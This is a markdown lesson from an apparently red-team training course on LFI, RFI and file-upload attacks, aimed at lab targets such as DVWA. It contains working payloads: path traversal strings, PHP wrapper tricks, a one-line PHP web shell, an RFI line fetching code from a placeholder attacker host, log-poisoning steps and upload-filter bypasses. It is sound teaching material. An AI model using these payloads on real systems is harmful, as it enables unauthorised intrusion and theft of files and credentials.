---
title: LFI, RFI, and File Upload
status: draft
level: intermediate
time: 90 min
created: 2026-12-20
prerequisites: [02-web-attacks/01-http-and-burp, 03-exploitation/03-reverse-and-bind-shells]
tools: [burpsuite, curl]
lab-safe: yes
---

# Lesson 02.04 — LFI, RFI, and File Upload

> After this lesson you can read arbitrary files through LFI, escalate LFI to code execution (log poisoning / wrappers), and turn a file-upload feature into a web shell.

## 1. Concept

Three related ways an app mishandles files:

- **LFI (Local File Inclusion):** the app includes a file whose path you control, so you can read local files (`/etc/passwd`) and sometimes execute code.
- **RFI (Remote File Inclusion):** the app includes a file from a *URL* you control — point it at your own malicious script. Rarer (needs `allow_url_include`).
- **File upload:** the app lets you upload a file but fails to restrict type/location, so you upload a script and browse to it.

Analogy: LFI is reading any file in the building by writing its address on a request slip; upload is smuggling your own executable into a folder the server will run.

New terms (→ `GLOSSARY.md`): **path traversal**, **PHP wrapper**, **log poisoning**, **web shell**, **double extension**.

## 2. Why it matters

- **Defender's view:** fixed by never passing user input to file/include calls, allow-listing upload types, and storing uploads outside the web root. Detections watch for `../`, `php://`, and script uploads.
- **Attacker's view:** LFI reads config/creds; chained with log poisoning or an upload it becomes RCE — a very common OSCP foothold.

## 3. Essential payloads

| Payload | What it does |
|---------|--------------|
| `?page=../../../../etc/passwd` | Classic path traversal (Linux) |
| `?page=....//....//etc/passwd` | Bypass naive `../` stripping |
| `?page=php://filter/convert.base64-encode/resource=config.php` | Read PHP source (base64) |
| `?page=/var/log/apache2/access.log` | Target for log poisoning |
| `?page=php://input` + POST `<?php system($_GET['c']);?>` | Direct code exec (if enabled) |
| `?page=http://LHOST/shell.txt` | RFI (needs `allow_url_include`) |
| Upload `shell.php`, `shell.php.jpg`, `shell.phtml` | Web-shell upload variants |

## 4. Demonstration

**Read a file (LFI):**

```bash
curl 'http://192.168.56.141/index.php?page=../../../../etc/passwd'
```

```text
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

**Read PHP source instead of executing it (wrapper):**

```bash
curl 'http://192.168.56.141/index.php?page=php://filter/convert.base64-encode/resource=config.php' | base64 -d
```

**LFI → RCE via log poisoning:** send a request whose `User-Agent` is `<?php system($_GET['c']); ?>`, then include the log:

```text
GET /?page=/var/log/apache2/access.log&c=id
→ uid=33(www-data) ...
```

Then upgrade to a reverse shell (Lesson 03.03).

**Upload → web shell:** upload `shell.php` (`<?php system($_GET['c']); ?>`). If `.php` is blocked, try `shell.phtml`, `shell.php.jpg`, or spoof `Content-Type: image/jpeg` with magic bytes. Browse to it:

```bash
curl 'http://192.168.56.141/uploads/shell.php?c=id'
```

What to notice: LFI alone = read; LFI + a writable log or wrapper, or an upload = execute.

## 5. Hands-on practice

Target: *DVWA (LFI and Upload modules) on your lab.*

1. Confirm LFI by reading `/etc/passwd`.
2. Use the `php://filter` wrapper to read a PHP file's source.
3. Poison the Apache access log via `User-Agent`, include it, run `id`.
4. Upload a `.php` web shell; if blocked, bypass with an alternate extension/content-type.
5. From the web shell, catch a reverse shell back to your box.

## 6. Verification

- [ ] I read a local file through the parameter.
- [ ] I retrieved PHP source via a wrapper.
- [ ] I achieved code execution (log poisoning or upload).
- [ ] I escalated web-shell exec to an interactive reverse shell.

## 7. Check yourself

1. What's the difference between LFI and RFI?
2. Why does the `php://filter` base64 wrapper matter when reading `.php` files?
3. Describe the log-poisoning chain in one sentence.
4. Name three ways to bypass an upload extension filter.

(Answers at the bottom.)

## 8. Ethics and safety note

Reading arbitrary files and uploading shells is full compromise of the app/host. Only against lab targets or authorized scope. Remove any web shells you drop when your rules of engagement require cleanup. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save working LFI paths, the wrapper used, poisoning steps, and the upload bypass to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add web 02.04 (lfi rfi upload)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `../` stripped | Naive filter | Try `....//`, URL-encode, absolute paths |
| PHP file executes, no source | Reading not raw | Use `php://filter/convert.base64-encode` |
| Log include empty | Wrong log path/perms | Try `/var/log/nginx/`, `/proc/self/environ`, auth.log |
| Upload rejected | Extension/type check | `.phtml`/`.php5`, double extension, magic-byte + `Content-Type` |
| Shell uploaded, 404 | Wrong path | Discover the uploads dir (Lesson 02.02) |

## Further reading

- HackTricks "File Inclusion/Path Traversal" and "File Upload"; PayloadsAllTheThings LFI/Upload.

## Answers

1. LFI includes a local file on the server; RFI includes a remote file from a URL you control (needs `allow_url_include`).
2. PHP would otherwise *execute* the included `.php`; the filter base64-encodes it so you receive the raw source to decode.
3. Inject PHP into a value the server logs (e.g. User-Agent), then LFI-include that log file so the PHP runs.
4. Alternate extensions (`.phtml`, `.php5`), double extension (`shell.php.jpg`), spoofed `Content-Type`/magic bytes, null-byte/case tricks — any three.
